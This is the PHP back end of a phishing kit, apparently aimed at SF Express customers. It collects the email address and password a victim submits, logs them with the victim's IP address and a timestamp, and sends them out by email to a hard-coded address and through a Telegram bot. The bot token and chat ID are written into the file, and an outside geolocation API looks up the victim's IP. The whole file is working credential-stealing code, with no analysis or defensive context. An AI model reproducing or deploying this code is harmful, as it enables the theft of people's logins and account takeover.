<?php
ob_start();
session_start();

$url = json_decode(file_get_contents("http://api.ipinfodb.com/v3/ip-city/?key=7561153407:AAGOv8qTQCNjWQH4i5p74wG5zwgFqgABMG0&ip=".$_SERVER['REMOTE_ADDR']."&format=json"));
$country=$url->countryName;
$state=$url->regionName;

$your_email = "sauce1010@yandex.com";

if(isset($_POST['email']) && isset($_POST['passowrd'])) {
    $hi="#---------------------------[ FIXSWEB_SF_Express_logs...Telegram..@fixsx]----------------------------#\r\n";
    $hi.="Email Address      : {$_POST['email']}\r\n";
    $hi.="Password          : {$_POST['passowrd']}\r\n";
    $hi.="TIME				: ".date("d/m/Y h:i:sa")." GMT\r\n";
    $hi.="IP				:  {$_SERVER['REMOTE_ADDR']}\r\n";
    $hi.="#---------------------------[ FIXSWEB_WA.....+447455335919]----------------------------#\r\n";

    $save=fopen("logs.txt","a+");
    fwrite($save,$hi);
    fclose($save);

    $subject="#Express logs From  [ {$country}]";
    $headers="From: Logs FIXSWEB <fixsweb>  \r\n";
    $headers.="MIME-Version: 1.0\r\n";
    $headers.="Content-Type: text/plain; charset=UTF-8\r\n";
    @mail($your_email,$subject,$hi,$headers);

    $helper = array_keys($_SESSION);
    foreach ($helper as $key){
        unset($_SESSION[$key]);
    }

    $apiToken = "7561153407:AAGOv8qTQCNjWQH4i5p74wG5zwgFqgABMG0";
    $Token='sendMessage';
    $wellsbank = array('chat_id' => '7147979146','text' => $hi);			
    $botapi="https://api.telegram.org";
    $key = substr(sha1(mt_rand()),1,25);
    $response = file_get_contents("$botapi/bot$apiToken/$Token?" . http_build_query($wellsbank));
}
?>

